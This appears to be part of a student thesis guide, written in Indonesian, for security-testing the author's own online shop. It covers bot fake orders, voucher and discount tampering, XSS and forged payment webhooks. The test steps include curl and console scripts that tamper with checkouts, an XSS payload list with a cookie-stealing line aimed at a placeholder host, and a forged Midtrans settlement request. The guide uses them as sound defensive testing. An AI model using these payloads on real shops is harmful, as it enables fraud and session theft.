| 3 Jaringan | Tiga checkout tanpa token dari IP yang sama pasti skrip, jadi IP-nya ditahan | Active Response, Nginx `deny`, Nginx `limit_req` | **3** kali dalam **300 detik** → rule **110603** level 10 → blokir **1800 detik** + Telegram; Nginx juga membatasi 10 request per menit per IP (burst 5, lebih dari itu 503) |

**Yang menutup akar masalah.**

| Lapisan | Tools | Parameter |
|---|---|---|
| Pencegahan | Turnstile; **batas pesanan menunggu bayar** 3 per akun dan 5 per IP; pesanan tak dibayar kedaluwarsa 15 menit; Nginx `checkout_limit` | 429 `ACTIVE_PENDING_LIMIT`; 10 request per menit, burst 5 |
| Deteksi | `checkout_abuse` → **110600**; `bot_order_attempt` → **110602**. Pola berulang dari IP yang sama: **110601** (3 penolakan checkout dalam 10 menit, hanya tercatat) dan **110603** (3 checkout tanpa CAPTCHA dalam 5 menit: **blokir IP + Telegram**) | `frequency=3`, `timeframe=600` dan `300`, `same_field ip_address` |
| Respons | **110603: blokir IP 30 menit + Telegram** (bot). Batas pesanan menunggu bayar: dibatasi + dicatat | Active Response timeout 1800 |

**Langkah uji (varian inti, 10×): pesanan oleh bot tanpa token Turnstile.** Jalankan dari **IP uji** (Kali), karena varian ini memblokir IP selama 30 menit.

```bash
for i in 1 2 3; do
  curl -s -o /dev/null -w "%{http_code}\n" -H 'Content-Type: application/json' \
    -d '{"product_id":"GANTI_SLUG","quantity":1,"customer_name":"Bot Uji","customer_email":"bot.uji@example.com","customer_phone":"081200000000","payment_method":"va_bca"}' \
    https://saladinshop.duckdns.org/api/orders
  sleep 5
done
curl -s -o /dev/null -w "akses setelahnya: %{http_code}\n" https://saladinshop.duckdns.org/
```

**Hasil:** tiga kali **400** tanpa pesanan (alert **110602** ×3), lalu **110603**, Telegram, dan Active Response memblokir IP uji. Akses setelahnya **403**. ADMIN: `grep -F 'bot_order_attempt' ~/ecommerce-security/runtime-logs/security_events.log | tail -n 3 | cut -c1-230` dan `sudo tail -n 3 /var/ossec/logs/saladinshop-active-response.log`. Tunggu blokir berakhir sendiri (30 menit) sebelum ulangan berikutnya.

**Bukti tambahan (1×): batas pesanan menunggu bayar (tercatat, tanpa blokir).**

1. Login akun uji C. Buat **3 pesanan** Sandbox lewat halaman checkout (CAPTCHA diselesaikan), **jangan dibayar**.
2. Buat pesanan **ke-4** → alert di halaman, Network `POST /api/orders` → **429** `ACTIVE_PENDING_LIMIT`. Riwayat tetap 3 pending.
3. ADMIN: `grep -F '"event_type":"checkout_abuse"' ~/ecommerce-security/runtime-logs/security_events.log | tail -n 1 | cut -c1-230`. Alert **110600** tercatat di Wazuh, **tanpa** Telegram untuk satu kejadian. Akun C **tetap bisa** membuka website.
4. **Uji pola berulang:** ulangi pesanan ke-4 **dua kali lagi** (total 3 penolakan dalam 10 menit). Hasil: alert **110601** tercatat di Wazuh, **tanpa** pesan Telegram.
5. Setelah ±15 menit ketiga pesanan `expired` dan akun C bisa checkout lagi.
6. Checkout tanpa CAPTCHA sudah diuji di varian inti di atas.

   ```bash
   curl -s -w "\n%{http_code}\n" -H 'Content-Type: application/json' \
     -d '{"product_id":"GANTI_SLUG","quantity":1,"customer_name":"Bot Uji","customer_email":"bot.uji@example.com","customer_phone":"081200000000","payment_method":"va_bca"}' \
     https://saladinshop.duckdns.org/api/orders
   ```

   **Hasil:** **400**, tidak ada pesanan, alert **110602** (tercatat). Jalankan perintah itu **3 kali dalam 5 menit** untuk memicu **110603** (tercatat, tanpa Telegram).

Untuk 10 percobaan, pakai beberapa akun uji bergantian atau tunggu 15 menit agar pesanan kedaluwarsa. Banjir request ditahan Nginx (request ke-7 sudah ditolak), tidak diuji sebagai varian terpisah.

**Penjelasan untuk dosen.** "Fake order oleh bot memanfaatkan checkout yang tidak mewajibkan bayar di awal. Browser pelanggan yang sah selalu membawa token Turnstile, jadi tiga checkout tanpa token dalam 5 menit dari IP yang sama pasti skrip: IP-nya diblokir 30 menit dan admin diberi tahu lewat Telegram. Batas pesanan menunggu bayar tetap ada, tetapi penolakannya hanya dicatat karena pelanggan biasa juga bisa lupa membayar."

---

### S07 — Voucher Abuse

**Apa dan kenapa bisa terjadi.** Aturan voucher (sekali pakai per akun, minimal belanja, masa berlaku) hanya aman bila **dipaksakan di server**. Jika hanya ada di tampilan, penyerang bisa melewatinya dengan request langsung. Jika pemeriksaan dan pemakaian tidak atomik, dua checkout bersamaan bisa sama-sama lolos (*race condition*). Nilai diskon dari klien juga tidak boleh dipercaya. Akar masalahnya: **logika bisnis yang bisa dilewati atau dibalap**.

**Rantai sebab-akibat.**

| Tahap | Penjelasan |
|---|---|
| **Sebab** | Aturan voucher hanya aman bila dipaksakan di **server**. Jika hanya ada di tampilan, request langsung ke API melewatinya. Jika pengecekan dan pemakaian tidak atomik, dua checkout bersamaan sama-sama lolos. Nilai diskon dari klien tidak boleh dipercaya |
| **Yang dilakukan penyerang** | Memakai voucher berulang lewat API, mengirim dua checkout bersamaan, atau menyisipkan `discount_amount` palsu |
| **Akibat bila tidak dijaga** | Diskon terpakai berkali-kali, toko rugi |
| **Titik pemutus di sistem ini** | Validasi di server (sekali pakai per akun), kuota total penukaran per voucher, kunci transaksi per voucher dan akun, diskon dihitung server, dan field harga dari klien ditolak |

**Di balik layar saat uji.**

| Langkah uji | Yang terjadi di dalam sistem | Bukti |
|---|---|---|
| Pakai ulang voucher lewat tampilan | Server mencari pemakaian aktif atas voucher dan akun itu, menemukannya, lalu menolak | 400 "sudah pernah digunakan" |
| Pakai ulang lewat API langsung | Pemeriksaan yang sama berjalan di `POST /api/orders`, jadi melewati tampilan tidak membantu | 400 tanpa pesanan baru |
| Pencatatan | Event `voucher_abuse_attempt` dengan `reason=reuse` | Alert rule **110700** dan **110701** |

**Lapisan utama dan parameternya.**

| Lapisan | Kenapa lapisan ini | Tools | Parameter dan artinya |
|---|---|---|---|
| 7 Aplikasi | Penyerang menambahkan kolom diskon atau total harga ke isi permintaan checkout. Isi itu dibandingkan dengan aturan harga di server | Route order dan voucher, Prisma transaction, Wazuh | Diskon dan harga selalu dihitung ulang server; permintaan yang membawa kolom harga ditolak; voucher sekali pakai per akun; rule **110702** level 10 |
| 3 Jaringan | Tampilan toko tidak pernah mengirim kolom harga, jadi permintaan seperti itu pasti disengaja dan IP-nya ditahan; perangkat dan akun yang dipakai juga dibatasi aplikasi | Active Response, Nginx `deny`, Device & Akun Ban | Rule 110702 langsung memblokir **1800 detik** + Telegram |

**Yang menutup akar masalah.**

| Lapisan | Tools | Parameter |
|---|---|---|
| Pencegahan | Validasi di server (login, masa berlaku, minimal belanja, sekali pakai per akun); diskon dihitung server; **kunci transaksi per voucher+akun** (`pg_advisory_xact_lock`) menutup race condition; request yang membawa field harga (`total_amount`, `discount_amount`, dll.) **ditolak** | Voucher seed HEMAT5K: Rp5.000, minimal Rp30.000, kuota 100 penukaran untuk semua akun |
| Deteksi | `voucher_abuse_attempt` (`reason=reuse`) → **110700** dan **110701**; manipulasi harga → **110702** | — |
| Respons | **Manipulasi nilai diskon (110702): tolak + blokir IP 30 menit + Telegram + ban perangkat dan akun 30 menit.** Pemakaian ulang voucher: tolak + catat | Active Response timeout 1800 |

**Bukti tambahan: pakai ulang voucher (tercatat, tanpa blokir).**

1. Login **akun D** (belum pernah memakai HEMAT5K). Checkout produk ≥ Rp30.000 dengan HEMAT5K → diskon Rp5.000 diterapkan, pesanan dibuat. Bayar via Sandbox agar pemakaian berlaku permanen, atau biarkan pending (≤ 15 menit).
2. **Lewat tampilan:** terapkan HEMAT5K lagi → ditolak "sudah pernah digunakan" (400).
3. **Lewat API:** di halaman checkout (CAPTCHA diselesaikan, jangan klik bayar), F12 → **Console**:

   ```javascript
   (async () => {
     const r = await fetch('/api/orders', {
       method: 'POST', credentials: 'same-origin',
       headers: { 'Content-Type': 'application/json' },
       body: JSON.stringify({
         product_id: 'GANTI_SLUG_PRODUK', quantity: 1,
         customer_name: 'Uji Voucher D', customer_email: 'GANTI_EMAIL_AKUN_D',
         customer_phone: '081200000002', payment_method: 'va_bca',
         voucher_code: 'HEMAT5K', turnstile_token: window.turnstile.getResponse()
       })
     });
     console.log(r.status, await r.json());
   })();
   ```

   **Hasil:** **400** "sudah pernah Anda gunakan", tanpa pesanan baru.
4. ADMIN: `grep -F 'reason=reuse' ~/ecommerce-security/runtime-logs/security_events.log | tail -n 2 | cut -c1-230`. Dua event `reason=reuse`, alert **110701** tercatat di Wazuh, tanpa Telegram.
5. **Uji kuota voucher (1×).** HEMAT5K dibatasi **100 penukaran** untuk semua akun. Yang dihitung adalah pesanan yang sudah dibayar **dan** pesanan menunggu bayar yang belum kedaluwarsa; pesanan yang kedaluwarsa atau batal mengembalikan kuotanya. Supaya tidak perlu membuat 100 pesanan, turunkan kuota sementara sama dengan jumlah penukaran yang ada sekarang, lalu kembalikan. Di **EC2 App**:

   ```bash
   cd ~/ecommerce-security
   # 1) Lihat jumlah penukaran yang sedang dihitung, lalu set kuota sama dengan jumlah itu
   sudo docker compose -f docker-compose.aws.yml exec -T app node -e "
   const { PrismaClient } = require('@prisma/client'); const p = new PrismaClient();
   (async () => {
     const v = await p.voucher.findUnique({ where: { code: 'HEMAT5K' } });
     const now = new Date();
     const n = await p.voucherUsage.count({ where: { voucherId: v.id, OR: [
       { order: { paymentStatus: { in: ['paid','paid_manual'] } } },
       { order: { paymentStatus: { in: ['pending','pending_manual'] }, expiredAt: { gt: now } } } ] } });
     await p.voucher.update({ where: { id: v.id }, data: { maxRedemptions: n } });
     console.log('penukaran terhitung:', n, '-> kuota sementara:', n);
     await p.\$disconnect();
   })();"
   ```

   Lalu dari akun lain yang **belum pernah** memakai HEMAT5K, terapkan voucher di halaman checkout. **Hasil:** ditolak "Kuota voucher HEMAT5K sudah habis." (`POST /api/vouchers/validate` → 400, `QUOTA_EXHAUSTED`), dan checkout lewat API juga ditolak dengan pesan yang sama. Setelah itu **kembalikan kuota ke 100**:

   ```bash
   sudo docker compose -f docker-compose.aws.yml exec -T app node -e "
   const { PrismaClient } = require('@prisma/client'); const p = new PrismaClient();
   p.voucher.update({ where: { code: 'HEMAT5K' }, data: { maxRedemptions: 100 } })
    .then(v => { console.log('kuota dikembalikan:', v.maxRedemptions); return p.\$disconnect(); });"
   ```

   Kuota ini **tidak menghasilkan event keamanan**, karena voucher yang habis adalah keadaan normal, bukan serangan. Jika kuota hampir habis dan banyak orang checkout bersamaan, kuncian transaksi memastikan penukaran tidak melebihi 100: yang kalah berebut menerima 409 "Kuota voucher HEMAT5K sudah habis".

**Langkah uji (varian inti, 10×): manipulasi nilai diskon voucher (rule 110702).** Jalankan dari **IP uji** (bukan IP admin), karena varian ini memblokir IP selama 30 menit dan mem-ban perangkat serta akun uji.

1. **Login akun uji** di Firefox, buka halaman checkout produk (misalnya `/checkout/acc-minecraft-java-bedrock-edition`), selesaikan CAPTCHA, **jangan** klik bayar. Tekan **Mulai** di Laporan Efektivitas (S07).
2. **F12 → Console**, tempel kode ini (kolom diskon = harga produk, jadi diskon 100%). Pakai email uji, bukan email pribadi:

   ```javascript
   (async () => {
     const r = await fetch('/api/orders', {
       method: 'POST', credentials: 'same-origin',
       headers: { 'Content-Type': 'application/json' },
       body: JSON.stringify({
         product_id: 'acc-minecraft-java-bedrock-edition', quantity: 1,
         customer_name: 'Uji Voucher', customer_email: 'GANTI_EMAIL_AKUN_UJI',
         customer_phone: '081200000002', payment_method: 'va_bca',
         voucher_code: 'HEMAT5K', discount_amount: 199000,
         turnstile_token: window.turnstile.getResponse()
       })
     });
     console.log(r.status, await r.json());
   })();
   ```

3. **Hasil:** `400 "Data pesanan tidak valid."`, tanpa pesanan baru. Event `checkout_tampering_attempt` (`fields=discount_amount`) tercatat, lalu alert **110702**, Telegram, Active Response memblokir IP uji, dan aplikasi mem-ban **perangkat dan akun** uji 30 menit (`device_banned` 111100, `account_banned` 111101).
4. Muat ulang halaman dari IP uji: **403** oleh Nginx. Cek **IP Response** (IP uji, 30 menit) dan **Device & Akun Ban** (baris Perangkat dan Akun, pemicu `checkout_tampering_attempt`).
5. **Varian VPN:** nyalakan VPN di **Firefox yang sama** → tetap **403** dari aplikasi ("Akses perangkat ini dibatasi sementara"). Lalu buka dari **browser lain** (Chromium) dengan VPN → halaman toko terbuka.
6. ADMIN: `grep -E 'checkout_tampering_attempt|device_banned|account_banned' ~/ecommerce-security/runtime-logs/security_events.log | tail -n 3 | cut -c1-230` dan `sudo tail -n 3 /var/ossec/logs/saladinshop-active-response.log`.
7. Tunggu blokir IP dibuka otomatis (30 menit, `wazuh:auto-expire`), lalu buka ban perangkat dan akun di **Device & Akun Ban** sebelum ulangan berikutnya.

**Temuan (cukup disebut di pembahasan, tidak diuji 10×):** race condition pada pemakaian voucher ditutup dengan kunci transaksi. Manipulasi harga dari klien pada uji 3 November 2026 (total tetap Rp196.108, bukan Rp1.000) sekarang ditolak, dicatat sebagai `checkout_tampering_attempt`, dan memicu blokir IP melalui rule 110702.

**Penjelasan untuk dosen.** "Penyalahgunaan voucher adalah serangan pada logika bisnis, bukan pada kode. Aturan sekali pakai dipaksakan di server dan dikunci per transaksi, sehingga request langsung maupun checkout bersamaan tidak bisa memakai voucher dua kali. Yang diblokir adalah upaya mengubah nilai diskon dari browser: tampilan toko tidak pernah mengirim kolom diskon atau harga, jadi permintaan seperti itu pasti disengaja. Karena dilakukan dari browser akun pelanggan sendiri, perangkat dan akunnya juga di-ban, jadi ganti IP lewat VPN tidak membantu. Diskon selalu dihitung ulang di server, jadi diskon 100% tidak pernah berlaku. Pakai ulang voucher hanya dicatat karena pelanggan bisa lupa."

---

### S08 — Cross-Site Scripting (XSS)

**Apa dan kenapa bisa terjadi.** Jika input pengguna ditampilkan kembali di halaman **sebagai HTML**, browser bisa menjalankannya sebagai kode. Penyerang menyisipkan `<script>`, lalu kode itu berjalan di browser korban, misalnya mencuri sesi atau mengubah halaman checkout (pola *Magecart*). Akar masalahnya: **output tidak di-encode**.

**Rantai sebab-akibat.**

| Tahap | Penjelasan |
|---|---|
| **Sebab** | Input pengguna yang ditampilkan kembali sebagai HTML bisa dijalankan browser sebagai skrip |
| **Yang dilakukan penyerang** | Menyisipkan `<script>` di parameter atau form agar skripnya berjalan di browser korban |
| **Akibat bila tidak dijaga** | Pencurian sesi, pengalihan halaman, atau pencurian data checkout (pola *Magecart*) |
| **Titik pemutus di sistem ini** | React meng-escape semua output (pencegah utama). Cookie `HttpOnly` mengurangi dampak. Deteksi pola menolak dan mencatat. Wazuh memblokir sumbernya |

**Di balik layar saat uji.**

| Langkah uji | Yang terjadi di dalam sistem | Bukti |
|---|---|---|
| Buka URL berisi `<script>` | Browser meng-encode menjadi `%3Cscript%3E`. Middleware men-decode dulu, baru mencocokkan pola, lalu menjawab 400 | 400 tanpa pop-up |
| Pencatatan | Event `xss_attempt` | Alert rule **110800** |
| Respons | IP diblokir dan perangkat diban | `deny`, 403 |
| Bukti tambahan `<b>` | React mengganti `<` menjadi `&lt;`, sehingga tampil sebagai teks | Inspect elemen: `&lt;b&gt;` |

**Lapisan utama dan parameternya.**

| Lapisan | Kenapa lapisan ini | Tools | Parameter dan artinya |
|---|---|---|---|
| 7 Aplikasi | Kode skrip diselipkan di kolom pencarian supaya dijalankan di browser pengunjung. Isinya baru terbaca setelah sampai di aplikasi | Middleware (`query-inspection`), `detectXSS`, React, Wazuh | Decode URL sampai 3 putaran; pola skrip → **400**; React menampilkan input sebagai teks (`&lt;b&gt;`), jadi tidak pernah dijalankan; rule **110800** level 10 |
| 3 Jaringan | Setelah ketahuan, IP penyerang ditahan | Active Response, Nginx `deny` | Blokir **1800 detik** + Telegram; ditambah ban perangkat 30 menit |

**Yang menutup akar masalah.**

| Lapisan | Tools | Parameter |
|---|---|---|
| Pencegahan utama | **Output encoding React**: semua data ditampilkan sebagai teks | Tidak ada `dangerouslySetInnerHTML` pada data pengguna |
| Pengurang dampak | Cookie sesi dan perangkat `HttpOnly` | JavaScript tidak bisa membaca cookie |
| Pemantauan | Deteksi pola XSS di middleware dan API. URL **di-decode dulu** (`%3Cscript%3E` → `<script>`), sampai 3 putaran | Respons 400 |
| Respons | Rule **110800** → Active Response | Blokir IP 1800 detik + ban perangkat 30 menit |

**Langkah uji (varian inti: XSS di URL halaman, 10×).**

1. PENGUJI buka halaman utama (cookie perangkat terpasang), lalu: `https://saladinshop.duckdns.org/products?q=<script>alert('XSS-UJI')</script>`
   **Hasil:** **400** "Malicious or invalid request query parameters detected", **tanpa** pop-up.
2. Tunggu ±15 detik, buka halaman utama → **403**. Varian VPN dengan browser yang sama → tetap **403**.
3. ADMIN:

   ```bash
   grep -E '"event_type":"(xss_attempt|device_banned)"' ~/ecommerce-security/runtime-logs/security_events.log | tail -n 2 | cut -c1-230
   sudo grep -F '"id":"110800"' /var/ossec/logs/alerts/alerts.json | tail -n 1 | cut -c1-200
   ```

**Bukti tambahan (1×): output encoding.**

1. Login akun uji, checkout produk Sandbox, isi **Catatan Tambahan**: `<b>TEBAL-UJI</b> <i>miring</i>` (tanpa script, sehingga lolos deteksi).
2. Dalam **15 menit**, buka dashboard admin → **Semua Pesanan** → kolom **Catatan** (atau klik baris untuk kotak "Catatan Khusus dari Pembeli").
   **Hasil:** teks tampil **apa adanya** termasuk `<b>`, bukan huruf tebal. Inspect elemen: `&lt;b&gt;TEBAL-UJI&lt;/b&gt;`.

**Kumpulan payload uji (lebih realistis).** Kirim beberapa kategori payload XSS berikut ke `/products?q=` dari IP uji. Di sistem ini semuanya ditolak **400** oleh deteksi pola, dan andai lolos pun React tetap menyandikannya sebagai teks, tetapi kumpulan ini membuktikan deteksi tahan terhadap variasi. Kumpulan yang sama dipakai pada perbandingan Wazuh aktif/nonaktif (Lampiran F).

| Kategori | Contoh payload |
|---|---|
| Script klasik | `<script>alert(document.domain)</script>` |
| Atribut / event | `"><img src=x onerror=alert(1)>` , `"><svg/onload=alert(1)>` |
| Tanpa tag script | `<body onload=alert(1)>` , `<input autofocus onfocus=alert(1)>` |
| URI javascript | `<a href="javascript:alert(1)">klik</a>` |
| Uji HttpOnly (curi cookie) | `<script>new Image().src='//penampung-uji/?c='+document.cookie</script>` |
| Penyamaran | URL-encode `%3Cscript%3Ealert(1)%3C/script%3E` ; encode ganda `%253Cscript%253E` ; sisip `<scr<script>ipt>alert(1)</script>` ; huruf campur `<ScRiPt>alert(1)</ScRiPt>` |

Payload "curi cookie" dipakai untuk membuktikan mitigasi: seandainya skrip berjalan sekalipun, cookie `sv_did` dan cookie sesi berstatus `HttpOnly`, sehingga `document.cookie` tidak memuatnya dan tidak ada yang dapat dicuri. Alamat `//penampung-uji/` hanya contoh dan tidak pernah benar-benar dihubungi karena permintaan sudah ditolak 400.

Skrip kecil untuk mengirim seluruh daftar:

```python
# uji-xss.py — kirim daftar payload XSS ke aplikasi sendiri (pengujian skripsi).
import urllib.parse, urllib.request, urllib.error, time
BASE = "https://saladinshop.duckdns.org/products"
payloads = [
    "<script>alert(document.domain)</script>",
    '"><img src=x onerror=alert(1)>',
    '"><svg/onload=alert(1)>',
    "<body onload=alert(1)>",
    "<input autofocus onfocus=alert(1)>",
    '<a href="javascript:alert(1)">klik</a>',
    "<scr<script>ipt>alert(1)</script>",
    "<ScRiPt>alert(1)</ScRiPt>",
]
for p in payloads:
    url = BASE + "?q=" + urllib.parse.quote(p)
    try:
        code = urllib.request.urlopen(url, timeout=15).status
    except urllib.error.HTTPError as e:
        code = e.code
    except Exception as e:
        code = type(e).__name__
    print(f"{code}\t{p}")
    time.sleep(1)
```

**Bukti identitas: mengapa VPN di browser yang sama tetap terblokir, tetapi browser lain lolos.**

Lakukan **Prosedur Bukti Identitas (Lampiran D)** setelah IP penguji terblokir. Hasil yang diharapkan:

| Percobaan | IP | Cookie `sv_did` | Hasil | Penyebabnya |
|---|---|---|---|---|
| 1. Chrome, tanpa VPN | IP-A | cookie-1 | **403 dari Nginx** | IP-A diblokir |
| 2. Chrome yang sama + VPN | IP-B | cookie-1 (sama) | **403 dari middleware** | Perangkat cookie-1 diban |
| 3. Firefox atau incognito + VPN | IP-B | cookie-2 (baru) | **200 (lolos)** | Identitas baru |

Kaitan dengan XSS: cookie `sv_did` berstatus `HttpOnly`, sehingga skrip yang disisipkan penyerang **tidak bisa membacanya**. Buktikan dengan mengetik `document.cookie` di Console: `sv_did` tidak muncul.

**Penjelasan untuk dosen.** "XSS terjadi bila input ditampilkan sebagai HTML. Pencegahan utamanya output encoding React, yang membuktikan payload tidak pernah dijalankan walaupun lolos deteksi. Deteksi pola adalah lapisan pemantauan yang membuat percobaannya tercatat dan IP-nya diblokir."

---

### S09 — Manipulasi Webhook Pembayaran

**Apa dan kenapa bisa terjadi.** Setelah pelanggan membayar, Midtrans memanggil endpoint webhook di server toko. Endpoint itu **harus publik** supaya bisa dipanggil Midtrans. Jika server percaya isi pesannya, siapa pun bisa mengirim "pesanan sudah dibayar" dan mendapat produk tanpa membayar. Akar masalahnya: **endpoint publik yang mempercayai data dari luar**.

**Rantai sebab-akibat.**

| Tahap | Penjelasan |
|---|---|
| **Sebab** | Webhook harus bisa dipanggil publik supaya Midtrans bisa mengirim notifikasi. Jika server percaya pada isi pesan, siapa pun bisa mengaku "sudah bayar" |
| **Yang dilakukan penyerang** | Mengirim JSON notifikasi `settlement` palsu untuk pesanan yang belum dibayar |
| **Akibat bila tidak dijaga** | Produk digital terkirim tanpa pembayaran |
| **Titik pemutus di sistem ini** | Tanda tangan SHA-512 dengan kunci rahasia yang hanya diketahui Midtrans dan server, pencocokan nominal dengan database, dan status `paid` diklaim sekali |

**Di balik layar saat uji.**

| Langkah uji | Yang terjadi di dalam sistem | Bukti |
|---|---|---|
| Notifikasi palsu, tanda tangan acak | Server menghitung SHA-512 dengan kunci rahasianya, hasilnya tidak sama dengan yang dikirim | **403** `Invalid signature key`, alert rule **110900** |
| Akhir | Status pesanan tidak berubah | `paymentStatus: 'pending'` |

**Lapisan utama dan parameternya.**

| Lapisan | Kenapa lapisan ini | Tools | Parameter dan artinya |
|---|---|---|---|
| 7 Aplikasi | Pemberitahuan pembayaran palsu dikirim ke alamat webhook. Tanda tangannya hanya bisa dicocokkan aplikasi dengan *server key* | Route webhook, Wazuh | Tanda tangan = `SHA512(order_id + status_code + gross_amount + server key)`; salah → **403**, rule **110900** level 12 |
| 3 Jaringan | Pelanggan tidak pernah mengirim webhook, jadi pengirim pemberitahuan palsu ditahan berdasarkan IP | Active Response, Nginx `deny` | Blokir **1800 detik** + Telegram; IP resmi Midtrans dikecualikan supaya pembayaran sah tidak terblokir |

**Yang menutup akar masalah.**

| Lapisan | Tools | Parameter |
|---|---|---|
| Keaslian pengirim | **Tanda tangan SHA-512**: `SHA512(order_id + status_code + gross_amount + SERVER_KEY)`, dibandingkan secara *timing-safe*. `SERVER_KEY` hanya diketahui Midtrans dan server toko. Kalau kunci kosong, semua ditolak | Tanda tangan salah → 403 |
| Keutuhan data (pengaman pendukung, tidak diuji) | `gross_amount` harus sama dengan total pesanan di database | Beda → 400, rule 110901 |
| Pengiriman ganda | Pesanan diklaim `paid` hanya sekali (atomik) | Replay tidak mengirim produk dua kali |
| Deteksi | `invalid_payment_callback` → **110900** (tanda tangan); 110901 (nominal) tetap ada di sistem | — |
| Respons | **Tolak + blokir IP 30 menit + Telegram.** IP notifikasi Midtrans dikecualikan dari blokir, jadi pengirim sah tidak pernah ikut terblokir | Active Response timeout 1800; daftar pengecualian di skrip |

**Fokus skenario: satu varian.** Yang diuji hanya notifikasi dengan **tanda tangan salah**, karena penyerang tidak tahu *server key*. Varian nominal palsu dengan tanda tangan sah hanya mungkin kalau *server key* sudah bocor, jadi tidak diuji; pencocokan nominal (rule 110901) tetap ada di sistem sebagai pengaman pendukung.

**Persiapan.** Pastikan IP notifikasi Midtrans dan IP publik EC2 App sudah ada di daftar pengecualian skrip (bagian 2.4). Buat satu **pesanan uji pending** dengan akun pembeli biasa: lanjutkan sampai halaman pembayaran Midtrans muncul, lalu **jangan dibayar**. Catat dua nilai:

- **Kode pesanan tanpa `#`**, mis. `ORD-G4MHN2Z5`.
- **Total akhir** yang ditagih, yaitu harga setelah diskon ditambah **biaya layanan (Rp750 + 0,7%)**. Sistem ini tidak memakai pajak. Tulis tanpa titik ribuan dan tanpa "Rp", mis. total Rp35.995 ditulis `35995.00`.

Pesanan asli dipakai agar uji realistis: penyerang mengaku pesanan tertentu sudah dibayar dengan nominal yang benar, lalu dibuktikan pesanan itu tetap belum dibayar. Server sendiri **memeriksa tanda tangan lebih dulu** sebelum mencari pesanan, jadi tanda tangan palsu tetap dijawab 403 walaupun kode atau total salah ketik.

Buka **Laporan Efektivitas**, pilih S09, isi IP publik penguji, lalu tekan **Mulai**. Perintah `curl` di Kali tidak melewati VPN ekstensi browser, jadi IP-nya adalah IP publik biasa. Cek dulu dengan `curl -s https://checkip.amazonaws.com` dari terminal yang sama.

**Langkah uji: tanda tangan palsu** (dari **Kali**, penyerang tidak tahu server key):

```bash
ORDER_P=ORD-GANTI_KODE; TOTAL_P=GANTI_TOTAL    # contoh: ORDER_P=ORD-G4MHN2Z5; TOTAL_P=35995.00
curl -i -H 'Content-Type: application/json' \
  -d "{\"order_id\":\"$ORDER_P\",\"status_code\":\"200\",\"gross_amount\":\"$TOTAL_P\",\"transaction_status\":\"settlement\",\"fraud_status\":\"accept\",\"payment_type\":\"bank_transfer\",\"signature_key\":\"$(head -c 64 /dev/urandom | sha512sum | cut -d' ' -f1)\"}" \
  https://saladinshop.duckdns.org/api/payments/midtrans/webhook
```

**Hasil:** **403** "Invalid signature key". Pesanan tetap pending. Alert **110900**, Telegram, dan IP Kali **diblokir 30 menit** (akses berikutnya 403).

> Dengan tanda tangan acak, jawabannya **selalu 403**, apa pun kode pesanan dan totalnya, karena tanda tangan diperiksa sebelum pesanan dicari. Jawaban **200 OK "Webhook processed"** hanya muncul untuk tanda tangan yang sah. Kalau perintah ini menghasilkan 200, berarti *server key* di server kosong atau salah konfigurasi: hentikan uji dan periksa `MIDTRANS_SERVER_KEY` di EC2 App. Jawaban **400 "Missing required Midtrans webhook parameters"** berarti salah satu variabel kosong, biasanya karena baris `ORDER_P=...` belum dijalankan di terminal yang sama.
>
> Kalau aksesnya sudah **403 Forbidden dari Nginx** sebelum perintah dijalankan, IP Kali masih terblokir dari skenario sebelumnya. Tunggu blokirnya habis atau buka di halaman IP Response.

**Bukti yang diambil:** keluaran `curl` (403) dengan jam terlihat, notifikasi Telegram 110900, baris S09 di Laporan Efektivitas, Security Events `invalid_payment_callback`, IP Response, akses berikutnya dari Kali yang ditolak 403 oleh Nginx (`curl -I https://saladinshop.duckdns.org`), status pesanan yang tetap *pending* di halaman akun atau admin, dan IP yang dibuka otomatis setelah 30 menit.

**Verifikasi pesanan tidak berubah** (jalankan di **EC2 App**):

```bash
cd ~/ecommerce-security
ORDER_P=ORD-GANTI_KODE
sudo docker compose -f docker-compose.aws.yml exec -T app node -e "
const { PrismaClient } = require('@prisma/client'); const p = new PrismaClient();
p.order.findUnique({ where: { orderCode: process.argv[1] }, select: { paymentStatus: true, paidAt: true } })
 .then(r => { console.log(r); return p.\$disconnect(); });" "$ORDER_P"
```

**Hasil:** `paymentStatus: 'pending'`, `paidAt: null`.

**Penjelasan untuk dosen.** "Webhook harus publik, jadi server wajib memastikan pengirimnya asli. Tanda tangan SHA-512 memakai kunci rahasia yang hanya diketahui Midtrans dan toko. Notifikasi palsu dari penyerang pasti bertanda tangan salah karena dia tidak tahu kuncinya, jadi ditolak 403 dan pesanan tetap belum dibayar. Nominal juga dicocokkan dengan database sebagai pengaman tambahan, tapi itu tidak saya uji karena hanya relevan kalau kunci sudah bocor. Pengirim pemberitahuan palsu diblokir karena pelanggan tidak pernah mengirim webhook; IP resmi Midtrans dikecualikan supaya pembayaran sah tidak pernah ikut terblokir."

---

### S10 — Reset Password Abuse (pembajakan akun lewat token reset)

**Apa dan kenapa bisa terjadi.** Fitur lupa password mengirim tautan berisi token ke email pemilik akun. Siapa pun yang memegang token sah bisa mengganti password akun itu, **tanpa perlu tahu password lama**. Di dunia nyata, penyerang biasanya **sudah mengetahui email korban** (dari kebocoran data, forum jual-beli akun, atau kontak transaksi). Ia lalu menekan **Lupa Password** atas nama korban, sehingga ada satu token sah milik korban yang aktif selama satu jam, lalu mencoba **menebak atau memalsukan token** itu pada tautan `/reset-password?token=...`. Kalau token lemah, bisa ditebak, atau tautannya bisa dibelokkan, penyerang mengganti password korban lalu login memakai email korban yang sudah ia ketahui, dan menguasai akun berikut produk digital yang sudah dibeli.

**Keuntungan bagi penyerang (motif nyata).** Akun pelanggan di toko ini menyimpan produk digital bernilai, misalnya akun Minecraft atau Roblox yang sudah dibayar. Dengan membajak akun lewat reset password, penyerang mengambil atau menjual kembali produk tersebut tanpa membayar. Inilah yang membedakan S10 dari sekadar "mengetik token asal": serangan ini mengincar akun orang lain yang emailnya sudah diketahui.

**Rantai sebab-akibat.**

| Tahap | Penjelasan |
|---|---|
| **Sebab** | Token reset adalah "kunci cadangan" akun. Kalau bisa ditebak, dipakai ulang, atau tautannya dibuat dari header permintaan, penyerang bisa mendapatkannya |
| **Yang dilakukan penyerang** | Sudah tahu email korban → menekan lupa password atas nama korban → menebak token pada halaman reset; atau membanjiri permintaan lupa password |
| **Akibat bila tidak dijaga** | Password korban diganti, akun dan produk digitalnya dikuasai dan dijual kembali |
| **Titik pemutus di sistem ini** | Token acak 32 byte = 64 karakter hex (256 bit), disimpan sebagai hash, berlaku 1 jam, sekali pakai, semua sesi dicabut setelah reset; tautan dibuat dari `APP_BASE_URL`; Turnstile menahan bot; pembatas laju; Wazuh mengenali token palsu berulang dan memblokir IP |

